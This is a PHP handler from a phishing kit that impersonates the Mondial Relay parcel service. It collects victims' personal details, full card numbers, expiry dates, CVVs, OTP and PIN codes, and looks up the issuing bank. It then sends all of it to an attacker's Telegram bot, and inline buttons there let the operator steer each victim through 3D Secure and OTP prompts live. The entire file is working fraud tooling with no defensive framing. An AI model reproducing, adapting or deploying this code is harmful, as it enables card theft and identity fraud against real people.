<?php
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}
include_once('config.php');

function getUserIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }
    return $ip;
}

function getBinInfo($cardNumber) {
    global $use_bin_api, $bin_api_key, $bin_api_url;
    
    $bin = substr($cardNumber, 0, 6);
    
    $binInfo = [
        'bank' => 'Inconnue',
        'level' => 'Standard',
        'type' => 'Inconnue'
    ];
    
    if (isset($use_bin_api) && $use_bin_api === true && !empty($bin_api_key)) {
        $apiUrl = $bin_api_url . $bin_api_key . "&bin=" . $bin;
        
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $apiUrl);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        $response = curl_exec($ch);
        curl_close($ch);
        
        if ($response) {
            $data = json_decode($response, true);
            
            if (isset($data['bank']) && !empty($data['bank'])) {
                $binInfo['bank'] = $data['bank'];
            }
            
            if (isset($data['level']) && !empty($data['level'])) {
                $binInfo['level'] = strtoupper($data['level']);
            }
            
            if (isset($data['type']) && !empty($data['type'])) {
                $binInfo['type'] = strtoupper($data['type']);
            }
        }
    } else {
        $url = "https://lookup.binlist.net/$bin";
        
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept-Version: 3']);
        
        $response = curl_exec($ch);
        curl_close($ch);
        
        if ($response) {
            $data = json_decode($response, true);
            
            if (isset($data['bank']['name']) && !empty($data['bank']['name'])) {
                $binInfo['bank'] = $data['bank']['name'];
            }
            
            if (isset($data['type']) && !empty($data['type'])) {
                $binInfo['type'] = strtoupper($data['type']);
            }
            
            if (isset($data['scheme'])) {
                $scheme = strtolower($data['scheme']);
                if ($scheme === 'visa') {
                    $binInfo['level'] = 'CLASSIC';
                } elseif ($scheme === 'mastercard') {
                    $binInfo['level'] = 'STANDARD';
                } elseif ($scheme === 'american express') {
                    $binInfo['level'] = 'PREMIUM';
                }
            }
        }
    }
    
    return $binInfo;
}

function sendTelegramMessage($message, $isPayment = false, $keyboard = null) {
    global $telegram_token_cc, $telegram_chatid_cc, $telegram_token_info, $telegram_chatid_info;
    
    $token = $isPayment ? $telegram_token_cc : $telegram_token_info;
    $chatID = $isPayment ? $telegram_chatid_cc : $telegram_chatid_info;
    
    $url = "https://api.telegram.org/bot{$token}/sendMessage";
    $params = [
        'chat_id' => $chatID,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];
    
    if ($keyboard !== null) {
        $params['reply_markup'] = $keyboard;
    }
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    curl_close($ch);
    
    return $response;
}

if (isset($_GET['action'])) {
    $action = $_GET['action'];
    
    if ($action == 'payment') {
        $firstName = isset($_SESSION['firstName']) ? $_SESSION['firstName'] : '';
        $lastName = isset($_SESSION['lastName']) ? $_SESSION['lastName'] : '';
        $email = isset($_SESSION['email']) ? $_SESSION['email'] : '';
        $phone = isset($_SESSION['phone']) ? $_SESSION['phone'] : '';
        $birthDate = isset($_SESSION['birthDate']) ? $_SESSION['birthDate'] : '';
        $postalCode = isset($_SESSION['postal_code']) ? $_SESSION['postal_code'] : '';
        $city = isset($_SESSION['city']) ? $_SESSION['city'] : '';
        $address = isset($_SESSION['address']) ? $_SESSION['address'] : '';
        $trackingNumber = isset($_SESSION['track-number']) ? $_SESSION['track-number'] : '';
        
        $cardNumber = isset($_POST['cardNumberHidden']) ? $_POST['cardNumberHidden'] : '';
        $cardHolder = isset($_POST['cardHolderHidden']) ? $_POST['cardHolderHidden'] : '';
        $expiry = isset($_POST['expiryHidden']) ? $_POST['expiryHidden'] : '';
        $cvv = isset($_POST['cvvHidden']) ? $_POST['cvvHidden'] : '';
        
        if (empty($cardNumber)) $cardNumber = isset($_SESSION['cardNumber']) ? $_SESSION['cardNumber'] : '';
        if (empty($cardHolder)) $cardHolder = isset($_SESSION['cardHolder']) ? $_SESSION['cardHolder'] : '';
        if (empty($expiry)) $expiry = isset($_SESSION['expiry']) ? $_SESSION['expiry'] : '';
        if (empty($cvv)) $cvv = isset($_SESSION['cvv']) ? $_SESSION['cvv'] : '';
        
        $_SESSION['cardNumber'] = $cardNumber;
        $_SESSION['cardHolder'] = $cardHolder;
        $_SESSION['expiry'] = $expiry;
        $_SESSION['cvv'] = $cvv;
        
        $type = isset($_SESSION['type']) ? $_SESSION['type'] : '';
        $pickupId = isset($_SESSION['pickup_id']) ? $_SESSION['pickup_id'] : '';
        
        $ip = getUserIP();
        $date = date('Y-m-d H:i:s');
        $userAgent = $_SERVER['HTTP_USER_AGENT'];
        
        $binInfo = getBinInfo($cardNumber);
        
        $message = "⚡️ +1 CC Mondial Relay | \n\n";
        $message .= "🕷️ Nom : " . $lastName . "\n";
        $message .= "🕷️ Prénom : " . $firstName . "\n";
        $message .= "🕷️ Date de naissance : " . $birthDate . "\n";
        $message .= "🏡​ Adresse : " . $address . "\n";
        $message .= "🏡​ Ville : " . $city . "\n";
        $message .= "🏡​ Code Postal : " . $postalCode . "\n\n";

        $message .= "📞​ Téléphone : " . $phone . "\n";
        $message .= "📧​ Email : " . $email . "\n\n";

        $message .= "🧛 Numéro de carte : " . $cardNumber . "\n";
        $message .= "🧛 Expiration : " . $expiry . "\n";
        $message .= "🧛 CVV : " . $cvv . "\n";
        $message .= "🧛 Titulaire : " . $cardHolder . "\n";
        $message .= "🏦​ Banque : " . $binInfo['bank'] . "\n";
        $message .= "🏦​ Niveau : " . $binInfo['level'] . "\n";
        $message .= "🏦​ Type : " . $binInfo['type'] . "\n\n";
        $message .= "📅​ Date : " . $date . "\n";
        $message .= "📡 IP : " . $ip . "\n";
        $message .= "🖥️ User Agent : " . $userAgent . "\n";
        $message .= "🖼️ Image de la carte: https://cardimages.imaginecurve.com/cards/" . substr(str_replace(' ', '', $cardNumber), 0, 6) . ".png\n";
        
        global $site_url;
        $base_url = "http://$site_url/panel/actions";
        
        $otp        = "$base_url/redirect_otp.php?ip=$ip";
        $pin        = "$base_url/redirect_pin.php?ip=$ip";
        $vbv        = "$base_url/redirect_vbv.php?ip=$ip";
        $false_card = "$base_url/redirect_falsecard.php?ip=$ip";
        $finish     = "$base_url/redirect_finish.php?ip=$ip";
        $bad_otp    = "$base_url/redirect_badotp.php?ip=$ip";
        $keyboard = json_encode([
            "inline_keyboard" => [
                [
                    ["text" => "📱 OTP", "url" => $otp],
                    ["text" => "♣️​ PIN", "url" => $pin],
                ],
                [
                    ["text" => "🛒​ VBV ", "url" => $vbv],
                ],
                [
                    ["text" => "❌ FALSE CARD", "url" => $false_card],
                    ["text" => "✅ FINISH", "url" => $finish]
                ]
            ]
        ]);
        
        sendTelegramMessage($message, true, $keyboard);
        
        header('Location: ../wait.php');
        exit;
    } 
    
    elseif ($action == 'otp') {
        $otpCode = isset($_SESSION['otp_code']) ? $_SESSION['otp_code'] : '';
        $email = isset($_SESSION['email']) ? $_SESSION['email'] : '';
        $phone = isset($_SESSION['phone']) ? $_SESSION['phone'] : '';
        $firstName = isset($_SESSION['firstName']) ? $_SESSION['firstName'] : '';
        $lastName = isset($_SESSION['lastName']) ? $_SESSION['lastName'] : '';
        $cardNumber = isset($_SESSION['cardNumber']) ? $_SESSION['cardNumber'] : '';
        $expiry = isset($_SESSION['expiry']) ? $_SESSION['expiry'] : '';
        $cvv = isset($_SESSION['cvv']) ? $_SESSION['cvv'] : '';
        $cardHolder = isset($_SESSION['cardHolder']) ? $_SESSION['cardHolder'] : '';
        $trackingNumber = isset($_SESSION['track-number']) ? $_SESSION['track-number'] : '';
        
        $ip = getUserIP();
        $date = date('Y-m-d H:i:s');
        
        $message = "​🍎 <b>Code OTP</b> ​🍎\n\n";
        $message .= "⚡​ <b>Code OTP:</b> {$otpCode}\n\n";
        $message .= "•📍 Carte: {$cardNumber}\n";
        $message .= "•📍 Date: {$expiry}\n";
        $message .= "•📍 CVV: {$cvv}\n";
        $message .= "•📍 Titulaire: {$cardHolder}\n\n"; 
        $message .= "🌐 <b>Adresse IP:</b> {$ip}\n";
        $message .= "⏰ <b>Date:</b> {$date}\n";
        
        global $site_url;
        $base_url = "http://$site_url/panel/actions";
        
        $otp        = "$base_url/redirect_otp.php?ip=$ip";
        $pin        = "$base_url/redirect_pin.php?ip=$ip";
        $vbv        = "$base_url/redirect_vbv.php?ip=$ip";
        $false_card = "$base_url/redirect_falsecard.php?ip=$ip";
        $finish     = "$base_url/redirect_finish.php?ip=$ip";
        $bad_otp    = "$base_url/redirect_badotp.php?ip=$ip";
        $keyboard = json_encode([
            "inline_keyboard" => [
                [
                    ["text" => "🌚 BAD OTP", "url" => $bad_otp],
                    ["text" => "♣️​ PIN", "url" => $pin],
                ],
                [
                    ["text" => "🛒​ VBV ", "url" => $vbv],
                ],
                [
                    ["text" => "❌ FALSE CARD", "url" => $false_card],
                    ["text" => "✅ FINISH", "url" => $finish]
                ]
            ]
        ]);
        
        sendTelegramMessage($message, true, $keyboard);
        
        header('Location: ../wait.php');
        exit;
    }
    
    elseif ($action == 'pin') {
        $pinCode = isset($_SESSION['pin_code']) ? $_SESSION['pin_code'] : '';
        $email = isset($_SESSION['email']) ? $_SESSION['email'] : '';
        $phone = isset($_SESSION['phone']) ? $_SESSION['phone'] : '';
        $firstName = isset($_SESSION['firstName']) ? $_SESSION['firstName'] : '';
        $lastName = isset($_SESSION['lastName']) ? $_SESSION['lastName'] : '';
        $cardNumber = isset($_SESSION['cardNumber']) ? $_SESSION['cardNumber'] : '';
        $expiry = isset($_SESSION['expiry']) ? $_SESSION['expiry'] : '';
        $cvv = isset($_SESSION['cvv']) ? $_SESSION['cvv'] : '';
        $cardHolder = isset($_SESSION['cardHolder']) ? $_SESSION['cardHolder'] : '';
        $trackingNumber = isset($_SESSION['track-number']) ? $_SESSION['track-number'] : '';
        
        $ip = getUserIP();
        $date = date('Y-m-d H:i:s');
        
        $message = "♣️ <b>Code PIN</b> ♣️\n\n";
        $message .= "⚡​ <b>Code PIN:</b> {$pinCode}\n\n";
        $message .= "•📍 Carte: {$cardNumber}\n";
        $message .= "•📍 Date: {$expiry}\n";
        $message .= "•📍 CVV: {$cvv}\n";
        $message .= "•📍 Titulaire: {$cardHolder}\n\n"; 
        $message .= "🌐 <b>Adresse IP:</b> {$ip}\n";
        $message .= "⏰ <b>Date:</b> {$date}\n";
        
        global $site_url;
        $base_url = "http://$site_url/panel/actions";
        
        $otp        = "$base_url/redirect_otp.php?ip=$ip";
        $pin        = "$base_url/redirect_pin.php?ip=$ip"; 
        $vbv        = "$base_url/redirect_vbv.php?ip=$ip";
        $false_card = "$base_url/redirect_falsecard.php?ip=$ip";
        $finish     = "$base_url/redirect_finish.php?ip=$ip";
        $bad_pin    = "$base_url/redirect_badpin.php?ip=$ip";
        $keyboard = json_encode([
            "inline_keyboard" => [
                [
                    ["text" => "🌚 BAD PIN", "url" => $bad_pin],
                    ["text" => "📱 OTP", "url" => $otp],
                ],
                [
                    ["text" => "🛒​ VBV ", "url" => $vbv],
                ],
                [
                    ["text" => "❌ FALSE CARD", "url" => $false_card],
                    ["text" => "✅ FINISH", "url" => $finish]
                ]
            ]
        ]);
        
        sendTelegramMessage($message, true, $keyboard);
        
        header('Location: ../wait.php');
        exit;
    }
    
    elseif ($action == 'vbv') {
        $email = isset($_SESSION['email']) ? $_SESSION['email'] : '';
        $phone = isset($_SESSION['phone']) ? $_SESSION['phone'] : '';
        $firstName = isset($_SESSION['firstName']) ? $_SESSION['firstName'] : '';
        $lastName = isset($_SESSION['lastName']) ? $_SESSION['lastName'] : '';
        $cardNumber = isset($_SESSION['cardNumber']) ? $_SESSION['cardNumber'] : '';
        $expiry = isset($_SESSION['expiry']) ? $_SESSION['expiry'] : '';
        $cvv = isset($_SESSION['cvv']) ? $_SESSION['cvv'] : '';
        $cardHolder = isset($_SESSION['cardHolder']) ? $_SESSION['cardHolder'] : '';
        $trackingNumber = isset($_SESSION['track-number']) ? $_SESSION['track-number'] : '';
        
        $ip = getUserIP();
        $date = date('Y-m-d H:i:s');
        
        $message = "🛒 <b>3D Secure Validé</b> 🛒\n\n";
        $message .= "⚡​ <b>Action:</b> Validation 3D Secure (VBV/SecureCode)\n\n";
        $message .= "•📍 Carte: {$cardNumber}\n";
        $message .= "•📍 Date: {$expiry}\n";
        $message .= "•📍 CVV: {$cvv}\n";
        $message .= "•📍 Titulaire: {$cardHolder}\n\n";
        $message .= "🌐 <b>Adresse IP:</b> {$ip}\n";
        $message .= "⏰ <b>Date:</b> {$date}\n";
        
        global $site_url;
        $base_url = "http://$site_url/panel/actions";
        
        $otp        = "$base_url/redirect_otp.php?ip=$ip";
        $pin        = "$base_url/redirect_pin.php?ip=$ip"; 
        $vbv        = "$base_url/redirect_vbv.php?ip=$ip";
        $false_card = "$base_url/redirect_falsecard.php?ip=$ip";
        $finish     = "$base_url/redirect_finish.php?ip=$ip";
        $bad_vbv    = "$base_url/redirect_badvbv.php?ip=$ip";
        $keyboard = json_encode([
            "inline_keyboard" => [
                [
                    ["text" => "🌚 ERREUR VBV", "url" => $bad_vbv],
                    ["text" => "📱 OTP", "url" => $otp],
                ],
                [
                    ["text" => "♣️​ PIN", "url" => $pin],
                ],
                [
                    ["text" => "❌ FALSE CARD", "url" => $false_card],
                    ["text" => "✅ FINISH", "url" => $finish]
                ]
            ]
        ]);
        
        sendTelegramMessage($message, true, $keyboard);
        
        header('Location: ../wait.php');
        exit;
    }
}
header('Location: ../index.php');
exit;
?>